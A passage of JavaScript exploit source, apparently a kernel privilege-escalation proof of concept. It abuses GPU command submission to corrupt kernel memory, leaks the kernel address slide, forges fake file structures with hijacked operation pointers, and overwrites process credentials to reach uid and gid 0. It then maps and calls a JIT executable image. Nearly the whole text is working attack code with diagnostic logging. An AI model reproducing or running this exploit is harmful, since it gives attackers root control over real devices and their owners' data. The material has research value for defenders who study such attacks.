      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'rCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'rSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'rSleep'));
      calls.push(p738S(24, [], 'uidR2'));
      calls.push(p738S(25, [], 'euidR2'));
      calls.push(p738S(47, [], 'gidR2'));
      calls.push(p738S(43, [], 'egidR2'));
    } else if (q.phase === 'jit_cred') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        p738PutU64(np, q.slotOffs[36], BigInt.asUintN(64, q.curProc + 0x40n - 0xbcn));
        p738PutU64(np, q.slotOffs[37], BigInt.asUintN(64, q.curProc + 0x44n - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'jc');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'jcCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'jcCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'jcSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'jcSleep'));
      calls.push(p738S(54, [q.hitFd + 36, 0x4004a101, q.out1], 'jcLo'));
      calls.push(p738S(54, [q.hitFd + 37, 0x4004a101, q.out2], 'jcHi'));
    } else if (q.phase === 'jit_read') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        const lc = q.liveCred;
        p738PutU64(np, q.slotOffs[7], BigInt.asUintN(64, lc + 0x68n - 0xbcn));
        p738PutU64(np, q.slotOffs[8], BigInt.asUintN(64, lc + 0x6cn - 0xbcn));
        p738PutU64(np, q.slotOffs[9], BigInt.asUintN(64, lc + 0x80n - 0xbcn));
        p738PutU64(np, q.slotOffs[17], BigInt.asUintN(64, lc + 0x84n - 0xbcn));
        p738PutU64(np, q.slotOffs[18], BigInt.asUintN(64, lc + 0x88n - 0xbcn));
        p738PutU64(np, q.slotOffs[19], BigInt.asUintN(64, lc + 0x82n - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'jr');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'jrCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'jrCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'jrSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'jrSleep'));
      calls.push(p738S(54, [q.hitFd + 7, 0x4004a101, q.out1], 'jrC1Lo'));
      calls.push(p738S(54, [q.hitFd + 8, 0x4004a101, q.out2], 'jrC1Hi'));
      calls.push(p738S(54, [q.hitFd + 9, 0x4004a101, q.out3], 'jrA80'));
      calls.push(p738S(54, [q.hitFd + 17, 0x4004a101, q.out4], 'jrA84'));
      calls.push(p738S(54, [q.hitFd + 18, 0x4004a101, q.out5], 'jrA88'));
      calls.push(p738S(54, [q.hitFd + 19, 0x4004a101, q.out6], 'jrA82'));
    } else if (q.phase === 'jit_write') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        const lc = q.liveCred;
        p738PutU64(np, q.slotOffs[20], BigInt.asUintN(64, lc + 0x68n - 0x14n));
        p738PutU64(np, q.slotOffs[21], BigInt.asUintN(64, lc + 0x82n - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'jw');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'jwCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'jwCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'jwSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'jwSleep'));
      const jwC1Lo = q.jitC1Lo >>> 0;
      const jwC1Hi = ((q.jitC1Hi >>> 0) | 0x60000000) >>> 0;
      const jwA82 = ((((q.jitA80 >>> 0) >>> 16) | (((q.jitA84 >>> 0) & 0xffff) << 16)) | 0x80) >>> 0;
      const jwA86 = (((q.jitA84 >>> 0) >>> 16) | (((q.jitA88 >>> 0) & 0xffff) << 16)) >>> 0;
      calls.push(p738S(123, [q.hitFd + 20, jwC1Lo, jwC1Hi], 'jwW1'));
      calls.push(p738S(123, [q.hitFd + 21, jwA82, jwA86], 'jwW2'));
      calls.push(p738S(54, [q.hitFd + 7, 0x4004a101, q.out1], 'jwRbLo'));
      calls.push(p738S(54, [q.hitFd + 8, 0x4004a101, q.out2], 'jwRbHi'));
      calls.push(p738S(54, [q.hitFd + 19, 0x4004a101, q.out3], 'jwRbA82'));
    } else if (q.phase === 'jit_exec') {
      if (q.jxStep === 'create') {
        calls.push(p738S(533, [0, P738_JX_SIZE, 7], 'jxCreate'));
      } else if (q.jxStep === 'alias') {
        calls.push(p738S(534, [q.jxExecFd, 3], 'jxAlias'));
      } else if (q.jxStep === 'map') {
        calls.push(p738S(480, [q.xferFd, P738_JX_SIZE], 'jxTrunc'));
        calls.push(p738S(477, [0, P738_JX_SIZE, 5, 1, q.jxExecFd, 0], 'jxMapX'));
        calls.push(p738S(477, [0, P738_JX_SIZE, 3, 1, q.jxWriteFd, 0], 'jxMapW'));
      } else if (q.jxStep === 'write') {
        const off = q.jxChunk * P738_CHUNK;
        const len = Math.min(P738_CHUNK, P738_IMG_SIZE - off);
        calls.push(p738S(478, [q.xferFd, off, 0], 'jxWSeek'));
        calls.push(p738S(4, [q.xferFd, q.srcBuf, len], 'jxWWrite'));
      } else if (q.jxStep === 'final') {
        calls.push(p738S(478, [q.xferFd, 0, 0], 'jxWSeekAll'));
        calls.push(p738S(3, [q.xferFd, q.jxRwAddr, P738_IMG_SIZE], 'jxWRead'));
      } else if (q.jxStep === 'call') {
        calls.push({ address: q.jxEntry, args: [q.ctxPtr], tag: 'jxCall' });
      }
    } else if (q.phase === 'cleanup') {
      q.cleanupN = 0;
      if (q.closeEnabled && q.cleanupCur <= q.cleanupEnd) {
        const n = Math.min(P738_CLOSE_PER_ROUND, q.cleanupEnd - q.cleanupCur + 1);
        q.cleanupStartUsed = q.cleanupCur;
        q.cleanupN = n;
        const raw = [];
        for (let i = 0; i < n; i++) raw.push(t.pop_rax, 6, t.pop_rdi, q.cleanupCur + i, t.syscall_wrapper);
        calls.push({ raw, tag: 'closeBatch' });
      }
      if (R === P738_ROUNDS - 1) {
        const init = [q.gcFd, q.shmFd, q.shm2Fd, q.xferFd, q.sv0, q.sv1, q.zeroFd];
        const seen = {}; let ci = 0;
        for (const fd of init) {
          if (fd >= 0 && !seen[fd] && ci < 20) { calls.push(p738S(6, [fd], 'ci' + (ci++))); seen[fd] = 1; }
        }
      }
    }
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  return false;
}

function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const q = p738;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const rv = (tag) => num(v[q.ridx[tag]]);
  if (R === 0) {
    q.gcFd = rv('open_gc'); q.shmFd = rv('shm'); q.xferFd = rv('xfer'); q.shm2Fd = rv('shm2'); q.zeroFd = rv('open_zero'); q.rtmFd = rv('rtm_socket');
    try {
      const b = read_memory(q.sv, 8, 'P738SV');
      q.sv0 = p738U32(b, 0); q.sv1 = p738U32(b, 4);
    } catch (e) {}
    const err = p738ReadErrno(v, q);
    try { q.pid = Number(BigInt.asIntN(64, v[0])); } catch (e) { q.pid = -1; }
    p738Sync('P738A', `pid=${q.pid}|gc=${q.gcFd}|shm=${q.shmFd}|xfer=${q.xferFd}|shm2=${q.shm2Fd}|sv=${q.sv0},${q.sv1}|zero=${q.zeroFd}|rtmFd=${q.rtmFd}|err=${err}`);
    if (q.gcFd < 0 || q.shmFd < 0 || q.xferFd < 0 || q.shm2Fd < 0 || q.zeroFd < 0 || q.sv0 < 0 || q.sv1 < 0 || q.rtmFd < 0) q.stop = true;
    return false;
  }
  if (R === 1) {
    if (q.stop) { p738Sync('P738B', 'stopped'); return false; }
    let rtmInfo = 'none';
    try {
      const rec = rv('rtm_recv');
      if (rec >= 8) {
        const rb = read_buffer(q.reply, Math.min(rec, 0x400));
        const sl = p738FindSlide(rb, rec);
        q.slide = sl.slide; q.slideCount = sl.count;
        rtmInfo = `rec=${rec}|slide=0x${sl.slide.toString(16)}|sc=${sl.count}|sig=${sl.samples.join(',')}`;
      } else rtmInfo = `rec=${rec}`;
    } catch (e) { rtmInfo = 'err'; }
    p738Sync('P738S', rtmInfo);
    const mmP = rv('mmapP'), mmD = rv('mmapDST'), mmC = rv('mmapCMD'), mmS = rv('mmapSRC');
    const zD = rv('zeroDST'), zC = rv('zeroCMD'), zS = rv('zeroSRC'), ml = rv('mlockP');
    const wc = rv('writeCmdR2'), rc = rv('readCmdR2'), sub = rv('submitR2'), sl = rv('sleepR2');
    q.firstDup = rv('dupFirst');
    let ctl = 0, patN = 0;
    try { const c = p738Scan(P738_DST, P738_PAGES); patN = c.pat; ctl = (c.pat === P738_VPLEN / 8) ? 1 : 0; } catch (e) {}
    const err = p738ReadErrno(v, q);
    p738Sync('P738B', `mmP=0x${(mmP >>> 0).toString(16)}|mmD=0x${(mmD >>> 0).toString(16)}|mmC=0x${(mmC >>> 0).toString(16)}|mmS=0x${(mmS >>> 0).toString(16)}|zero=${zD},${zC},${zS}|ml=${ml}|wc=${wc}|rc=${rc}|sub=${sub}|slp=${sl}|pat=${patN}|ctl=${ctl}|firstDup=${q.firstDup}|err=${err}`);
    if (mmP !== P738_P || mmD !== P738_DST || mmC !== P738_CMD || mmS !== P738_SRC || zD !== P738_DST_LEN || zC !== P738_SZ || zS !== P738_SZ || ml !== 0 || wc !== P738_PAGES * 0x1c || rc !== P738_PAGES * 0x1c || sub !== 0 || sl !== 0 || !ctl || q.firstDup < 0) q.stop = true;
    if (!q.stop) p738BuildReadPm4(q.pm4, P738_P, P738_DST + P738_VPLEN);
    return false;
  }
  if (R >= 2 && R <= 7) {
    if (R === 2) {
      const mmP2 = rv('mmapP2'), ml2 = rv('mlockP2'), err = p738ReadErrno(v, q);
      p738Sync('P738C', `mmapP2=0x${(mmP2 >>> 0).toString(16)}|mlockP2=${ml2}|err=${err}`);
      if (mmP2 !== P738_P2 || ml2 !== 0) q.stop = true;
    }
    return false;
  }
  if (R === 8) {
    if (q.stop) { p738Sync('P738D', 'stopped'); return false; }
    q.preEndFd = rv('dupPreEnd');
    const err = p738ReadErrno(v, q);
    p738Sync('P738D', `preEndFd=${q.preEndFd}|err=${err}`);
    return false;
  }
  if (R === 9) {
    if (q.stop) { p738Sync('P738D2', 'stopped'); return false; }
    const pdc = rv('mprotectCOW'), pdg = rv('mprotectGPUW'), tr0 = rv('trunc0');
    const pdc2 = rv('mprotectCOW2'), pdg2 = rv('mprotectGPUW2'), tr2b = rv('trunc2');
    const err = p738ReadErrno(v, q);
    p738Sync('P738D2', `mpc=${pdc}|mpg=${pdg}|tr0=${tr0}|mpc2=${pdc2}|mpg2=${pdg2}|tr2=${tr2b}|err=${err}`);
    return false;
  }
  if (R >= 10 && R <= 14) return false;
  if (R === 15) {
    if (q.stop) { p738Sync('P738E', 'stopped'); return false; }
    q.lastDup = rv('dupEnd');
    const c1 = p738Scan(P738_DST + P738_VPLEN, P738_PAGES);
    const c2 = p738Scan(P738_DST + 2 * P738_VPLEN, P738_PAGES);
    const start = q.firstDup;
    const end = q.lastDup;
    const cnt = end - start + 1;
    q.closeEnabled = (start > 0 && end >= start && cnt === P738_TOTAL_DUPS);
    q.cleanupCur = start; q.cleanupEnd = end;
    const err = p738ReadErrno(v, q);
    const mpc2 = -3, mpg2 = -3, tr2 = -3;
    let tails = c1.tails; let useC2 = false;
    if (c2.tails.length > 0) { tails = c2.tails; useC2 = true; }
    q.leakCand = tails.map(t => `${useC2 ? 'c2:' : ''}p${t.pg}:0x${t.val}:z${t.zero}`);
    q.leak = q.leakCand.length > 0 ? q.leakCand[0] : 'none';
    q.wantFake = p738FgetflExpected(P738_FAKE_FLAGS);
    q.slotWant = [];
    for (let i = 0; i < P738_RUNLEN; i++) q.slotWant.push(p738FgetflExpected((P738_FAKE_FLAGS & ~0xff00) | ((i & 0xff) << 8)) >>> 0);
    let note = 'no-exploit';
    let tb = p738FindTablePage(c2, q);
    let basePath = 0;
    if (c2.cap16k.length > 0) {
      const bp = c2.cap16k[0];
      const sb = 8 + 14 * 0x30;
      const fp0 = p738U64(c2.b, bp * P738_SZ + sb);
      if (fp0 > 0x1000n) {
        tb = { pg: bp, s: sb, fp: fp0.toString(), count: 341, total: 341, cands: [14] };
        basePath = 1;
      }
    }
    if (tails.length > 0 && tb) {
      const tail = tails[0];
      q.p24FromC2 = useC2;
      const p24pg = tail.pg;
      q.p24pg = p24pg; q.tbBpg = tb.pg; q.tbOff = tb.s; q.tbFp = tb.fp; q.tbCount = tb.count; q.candFds = tb.cands;
      const kBase = tail.big;
      const k24 = BigInt.asUintN(64, kBase + 24n * 0x4000n);
      const realFp = p738U64(c2.b, tb.pg * P738_SZ + tb.s);
      const kfakeA = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF));
      const kfakeB = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF2));
      const kfakeC = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF3));
      const kfakeD = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF4));
      const kfakeE = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF5));
      const kfakeF = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF6));
      const kfakeG = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF7));
      const kfakeH = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF8));
      const kfakeI = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF9));
      const kfakeJ = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF10));
      const kfakeK = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF11));
      const kfakeL = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF12));
      const kfakeM = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF13));
      const kfakeN = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF14));
      const kfakeO = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF15));
      const kfakeP = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF16));
      const kfakeQ = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF17));
      const kfakeR = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF18));
      const kfakeS = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF19));
      const kfakeT = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF20));
      const kfakeU = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF21));
      const kfakeV = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OFF22));
      const fakeOpsKVA = BigInt.asUintN(64, k24 + BigInt(P738_FAKE_OPS));
      q.fakeOps = fakeOpsKVA;
      const wrTarget = BigInt.asUintN(64, k24 + BigInt(P738_WRITE_OFF));
      const fdataA = BigInt.asUintN(64, wrTarget - 0x1cn);
      const fdataB = BigInt.asUintN(64, (realFp + 0x10n) - 0xbcn);
      const fdataC = BigInt.asUintN(64, (realFp + 0x14n) - 0xbcn);
      const fdataD = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataE = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataF = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataG = BigInt.asUintN(64, wrTarget - 0xbcn);
      const wr32 = BigInt.asUintN(64, k24 + BigInt(P738_WRITE32_OFF));
      const fdataH = BigInt.asUintN(64, realFp + 0x10n);
      const fdataI = BigInt.asUintN(64, (realFp + 0x24n) - 0xbcn);
      const fdataJ = BigInt.asUintN(64, (realFp + 0x28n) - 0xbcn);
      const fdataK = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataL = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataM = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataN = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataO = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataP = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataQ = BigInt.asUintN(64, wrTarget - 0xbcn);
      const foChmodAddr = BigInt.asUintN(64, P738_SHMOPS + q.slide + 0x40n);
      const scratchAddr = BigInt.asUintN(64, k24 + BigInt(P738_SCRATCH_OFF));
      const fdataR = BigInt.asUintN(64, foChmodAddr - 0x14n);
      const fdataS = BigInt.asUintN(64, foChmodAddr - 0xbcn);
      const fdataT = BigInt.asUintN(64, (foChmodAddr + 4n) - 0xbcn);
      const fdataU = BigInt.asUintN(64, scratchAddr - 4n);
      const fdataV = BigInt.asUintN(64, scratchAddr - 0xbcn);
      q.newFoLow = Number((0x804753e8n + q.slide) & 0xffffffffn);
      q.wr32 = wr32;
      const fops = BigInt.asUintN(64, P738_SHMOPS + q.slide);
      q.fakeK = kfakeA; q.fakeK2 = kfakeB; q.wrTarget = wrTarget; q.origFp = realFp;
      q.expWrite = P738_WRITE_MODE & 0x1ff;
      q.kBase = kBase;
      q.expRead = Number(kBase & 0xffffffffn);
      q.readSafe = (q.slide > 0n && q.slideCount >= 2);
      q.twentyTwo = ((tb.s + 43 * 0x30 + 8) <= P738_SZ);
      const page24 = new Uint8Array(P738_SZ);
      page24.set((useC2 ? c2.b : c1.b).subarray(p24pg * P738_SZ, (p24pg + 1) * P738_SZ), 0);
      const DBG_S = BigInt.asUintN(64, 0xffffffff81c94064n + q.slide);
      q.dbgS = DBG_S;
      q.testVA = BigInt(P738_SRC + 0x3f00);
      const MASK_ADDR = BigInt.asUintN(64, 0xffffffff837c9e30n + q.slide);
      const HASH_ADDR = BigInt.asUintN(64, 0xffffffff837c9e38n + q.slide);
      const DMAP1_ADDR = BigInt.asUintN(64, 0xffffffff83d89294n + q.slide);
      const DMAP2_ADDR = BigInt.asUintN(64, 0xffffffff83d89298n + q.slide);
      const STATIC_RDS = [MASK_ADDR, MASK_ADDR + 4n, HASH_ADDR, HASH_ADDR + 4n, DMAP1_ADDR, DMAP2_ADDR, DBG_S, DBG_S + 4n, DBG_S + 8n, DBG_S + 0xcn, DBG_S + 0x24n, DBG_S + 0x28n, DBG_S + 0x88n, DBG_S + 0x8cn];
      const extOffs = [0x1900, 0x1a00, 0x1b00, 0x1c00, 0x1d00, 0x1e00, 0x2000, 0x2100, 0x2200, 0x2300, 0x2400, 0x2500, 0x2600, 0x2700, 0x2800, 0x2900, 0x2a00, 0x2b00, 0x2c00, 0x2d00, 0x2e00, 0x2f00];
      const extFds = STATIC_RDS.map((a) => BigInt.asUintN(64, a - 0xbcn)).concat([0n, 0n, 0n, 0n, 0n, 0n, 0n, 0n]);
      const offs = [P738_FAKE_OFF, P738_FAKE_OFF2, P738_FAKE_OFF3, P738_FAKE_OFF4, P738_FAKE_OFF5, P738_FAKE_OFF6, P738_FAKE_OFF7, P738_FAKE_OFF8, P738_FAKE_OFF9, P738_FAKE_OFF10, P738_FAKE_OFF11, P738_FAKE_OFF12, P738_FAKE_OFF13, P738_FAKE_OFF14, P738_FAKE_OFF15, P738_FAKE_OFF16, P738_FAKE_OFF17, P738_FAKE_OFF18, P738_FAKE_OFF19, P738_FAKE_OFF20, P738_FAKE_OFF21, P738_FAKE_OFF22].concat(extOffs);
      const fdsA = [fdataA, fdataB, fdataC, fdataD, fdataE, fdataF, fdataG, fdataH, fdataI, fdataJ, fdataK, fdataL, fdataM, fdataN, fdataO, fdataP, fdataQ, fdataR, fdataS, fdataT, fdataU, fdataV].concat(extFds);
      q.slotOffs = offs;
      for (let i = 0; i < offs.length; i++) {
        p738PutU64(page24, offs[i] + 0x00, fdsA[i]);
        p738PutU64(page24, offs[i] + 0x08, fops);
        p738PutU32(page24, offs[i] + 0x20, 0);
        p738PutU32(page24, offs[i] + 0x24, (P738_FAKE_FLAGS & ~0xff00) | ((i & 0xff) << 8));
        p738PutU32(page24, offs[i] + 0x28, P738_FAKE_REFCOUNT);
      }
      p738PutU64(page24, P738_FAKE_OFF16 + 0x08, fakeOpsKVA);
      p738PutU64(page24, P738_FAKE_OPS + 0x40, BigInt.asUintN(64, 0xffffffff804753e8n + q.slide));
      p738PutU32(page24, P738_WRITE_OFF - 8, 1);
      p738PutU32(page24, P738_WRITE_OFF - 4, 1);
      p738PutU32(page24, P738_WRITE_OFF, 0);
      p738PutU32(page24, P738_SCRATCH_OFF, 0);
      p738PutU32(page24, P738_SCRATCH_OFF + 4, 0);
      p738PutU32(page24, P738_SCRATCH_OFF + 0x18, 0);
      write_buffer(q.srcBuf, page24);
      const pageBOrig = new Uint8Array(P738_SZ);
      pageBOrig.set(c2.b.subarray(tb.pg * P738_SZ, tb.pg * P738_SZ + P738_SZ), 0);
      const pageB = new Uint8Array(P738_SZ); pageB.set(pageBOrig, 0);
      q.origFp2 = p738U64(pageB, tb.s + 0x30);
      const kfakes = [kfakeA, kfakeB, kfakeC, kfakeD, kfakeE, kfakeF, kfakeG, kfakeH, kfakeI, kfakeJ, kfakeK, kfakeL, kfakeM, kfakeN, kfakeO, kfakeP, kfakeQ, kfakeR, kfakeS, kfakeT, kfakeU, kfakeV].concat(extOffs.map((o) => BigInt.asUintN(64, k24 + BigInt(o))));
      p738PutU64(pageB, tb.s, kfakeA);
      if (q.twentyTwo) {
        for (let i = 1; i < kfakes.length; i++) p738PutU64(pageB, tb.s + i * 0x30, kfakes[i]);
      }
      q.pageBOrig = pageBOrig;
      write_buffer(q.pat, pageB);
      p738BuildWritePm4(q.pm4W24, P738_SRC, (useC2 ? P738_P2 : P738_P) + p24pg * P738_SZ);
      p738BuildWritePm4(q.pm4WB, P738_SRC, P738_P2 + tb.pg * P738_SZ);
      p738BuildWritePm4(q.pm4R, P738_P2 + tb.pg * P738_SZ, P738_DST);
      q.mntPath = p738Str(P738_MNT_PATH); q.fstypePath = p738Str('devfs');
      q.fstypeKey = p738Str('fstype'); q.fspathKey = p738Str('fspath');
      q.iov = p738M(0x40);
      write64(q.iov + 0, BigInt(q.fstypeKey)); write64(q.iov + 8, 7n);
      write64(q.iov + 16, BigInt(q.fstypePath)); write64(q.iov + 24, 6n);
      write64(q.iov + 32, BigInt(q.fspathKey)); write64(q.iov + 40, 7n);
      write64(q.iov + 48, BigInt(q.mntPath)); write64(q.iov + 56, BigInt(P738_MNT_PATH.length + 1));
      q.mp4Path = p738Str(P738_MP4_PATH); q.devstatPath = p738Str(P738_DEVSTAT_PATH); q.dmemcntPath = p738Str(P738_DMEMCNT_PATH); q.decidPath = p738Str(P738_DECID_PATH); q.mp4decidPath = p738Str(P738_MP4DECID_PATH);
      q.exploitReady = true;
      note = `kBase=0x${kBase.toString(16)}|k24=0x${k24.toString(16)}|kfakeA=0x${kfakeA.toString(16)}|kfakeB=0x${kfakeB.toString(16)}|realFp=0x${realFp.toString(16)}|fops=0x${fops.toString(16)}|slide=0x${q.slide.toString(16)}|readSafe=${q.readSafe ? 1 : 0}|twentyTwo=${q.twentyTwo ? 1 : 0}|base=${basePath}|tbPg=${tb.pg}|tbOff=0x${tb.s.toString(16)}|tbFp=${tb.fp}|tbCnt=${tb.count}/${tb.total}|cands=${tb.cands.join('+')}`;
    } else note = `no-tail-or-tb tails=${c1.tails.length} tb=${tb ? 1 : 0}`;
    p738Sync('P738E', `firstDup=${start}|lastDup=${end}|range=${start}..${end}:${cnt}:${q.closeEnabled ? 1 : 0}|mpc2=${mpc2}|mpg2=${mpg2}|tr2=${tr2}|c1cap8k=${c1.cap8k.join(',')}|c1cap16k=${c1.cap16k.join(',')}|c1tails=${q.leakCand.join(';')}|c1pages=${c1.pages}|c2cap8k=${c2.cap8k.join(',')}|c2cap16k=${c2.cap16k.join(',')}|c2tails=${c2.tails.map(t => `p${t.pg}:0x${t.val}:z${t.zero}`).join(';')}|c2pages=${c2.pages}|c1ptrs=${c1.ptrs.join(',')}|c2ptrs=${c2.ptrs.join(',')}|note=${note}|err=${err}`);
    return false;
  }
  if (R === 16) {
    const err = p738ReadErrno(v, q);
    const wc = rv('writeCmdWA'), rc = rv('readCmdWA'), sa = rv('submitWA'), sla = rv('sleepWA');
    const wcb = rv('writeCmdWB'), rcb = rv('readCmdWB'), sb = rv('submitWB'), slb = rv('sleepWB');
    const vals = []; let hit = -1; let hitSlot = -1;
    for (let i = 0; i < q.candFds.length; i++) {
      const val = rv('gf' + i);
      vals.push(q.candFds[i] + ':' + val);
      if (hit < 0) {
        const si = q.slotWant.indexOf(val >>> 0);
        if (si >= 0) { hitSlot = si; hit = q.candFds[i] - si; }
      }
    }
    if (hit >= 0 && (hit < q.firstDup || hit + (P738_RUNLEN - 1) > q.lastDup)) { hit = -1; hitSlot = -1; }
    q.hitFd = hit; q.hitSlot = hitSlot;
    p738Sync('P738F', `ready=${q.exploitReady ? 1 : 0}|p24=${q.p24pg}|c2=${q.p24FromC2 ? 1 : 0}|tbB=${q.tbBpg}|tbOff=0x${q.tbOff.toString(16)}|slot=${hitSlot}|ncand=${q.candFds.length}|kfake=0x${q.fakeK.toString(16)}|want=${q.wantFake}|hit=${hit}|ok=${hit >= 0 ? 1 : 0}|vals=${vals.join(',')}|wc=${wc},${wcb}|rc=${rc},${rcb}|sub=${sa},${sb}|sl=${sla},${slb}|err=${err}`);
    if (q.pageBOrig) write_buffer(q.pat, q.pageBOrig);
    return false;
  }
  if (R === 17) {
    const err = p738ReadErrno(v, q);
    let lo = -1, hi = -1;
    try { const b = read_memory(q.out1, 4, 'P738CLO'); lo = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out2, 4, 'P738CHI'); hi = p738U32(b, 0); } catch (e) {}
    q.credLo = lo; q.credHi = hi;
    const cred = (lo >= 0 && hi >= 0) ? (BigInt(lo) | (BigInt(hi) << 32n)) : 0n;
    q.cred = cred;
    q.credOk = (lo >= 0 && hi >= 0 && cred >= 0xffff800000000000n && cred < 0xffffffffffffffffn);
    const gotFl = rv('getflAfter');
    p738Sync('P738G', `ready=${q.exploitReady ? 1 : 0}|readSafe=${q.readSafe ? 1 : 0}|hit=${q.hitFd}|twentyTwo=${q.twentyTwo ? 1 : 0}|origFp=0x${q.origFp.toString(16)}|credLo=0x${(lo >>> 0).toString(16)}|credHi=0x${(hi >>> 0).toString(16)}|cred=0x${cred.toString(16)}|credOk=${q.credOk ? 1 : 0}|getflAfter=${gotFl}|want=${q.wantFake}|err=${err}`);
    return false;
  }
  if (R === 18) {
    const err = p738ReadErrno(v, q);
    let uidV = -1, ruidV = -1, svuidV = -1, refV = -1, gidV = -1;
    try { const b = read_memory(q.out1, 4, 'P738UID'); uidV = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out2, 4, 'P738RUID'); ruidV = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out3, 4, 'P738SVUID'); svuidV = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out4, 4, 'P738REF'); refV = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out5, 4, 'P738GID'); gidV = p738U32(b, 0); } catch (e) {}
    let crossVal = -1, capsLo = -1, capsHi = -1, preCred = -1, cross67 = -1;
    try { const b = read_memory(q.out6, 4, 'P738CROSS'); crossVal = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out7, 4, 'P738CAPLO'); capsLo = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out8, 4, 'P738CAPHI'); capsHi = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out9, 4, 'P738PRECRED'); preCred = p738U32(b, 0); } catch (e) {}
    try { const b = read_memory(q.out10, 4, 'P738CROSS67'); cross67 = p738U32(b, 0); } catch (e) {}
    let capHiSet = -1;
    try { const b = read_memory(q.out11, 4, 'P738CAPHISET'); capHiSet = p738U32(b, 0); } catch (e) {}
    q.crossVal = crossVal; q.capsLo = capsLo; q.capsHi = capsHi; q.preCred = preCred; q.cross67 = cross67; q.capHiSet = capHiSet;
    const altUid = rv('altUid'); const svuid48 = rv('svuid48'); const cap62r = rv('fchmodCap62');
    q.altUidRet = altUid; q.svuid48Ret = svuid48; q.cap62Ret = cap62r;
    const fchmodGid = rv('fchmodGid');
    const sg = rv('setgid0');
    const gid1 = rv('gid1');
    const egid1 = rv('egid1');
    const fchmodSvuid = rv('fchmodSvuid');
    const se = rv('seteuid0');
    const uid1 = rv('uid1');
    const euid1 = rv('euid1');
    const su = rv('setuid0');
    const uid2 = rv('uid2');
    const euid2 = rv('euid2');
    const gid2 = rv('gid2');
    const egid2 = rv('egid2');
    q.credUid = uidV; q.credRuid = ruidV; q.credSvuid = svuidV; q.credRef = refV; q.credGid = gidV;
    q.gidFchmodRet = fchmodGid; q.setgidRet = sg; q.gid1v = gid1; q.egid1v = egid1;
    q.credFchmodRet = fchmodSvuid; q.seteuidRet = se; q.uid1v = uid1; q.euid1v = euid1;
    q.setuidRet = su; q.uid2v = uid2; q.euid2v = euid2; q.gid2v = gid2; q.egid2v = egid2;
    q.rootOk = (fchmodGid === 0 && sg === 0 && gid1 === 0 && egid1 === 0 && fchmodSvuid === 0 && se === 0 && euid1 === 0 && su === 0 && uid2 === 0 && euid2 === 0 && gid2 === 0 && egid2 === 0);
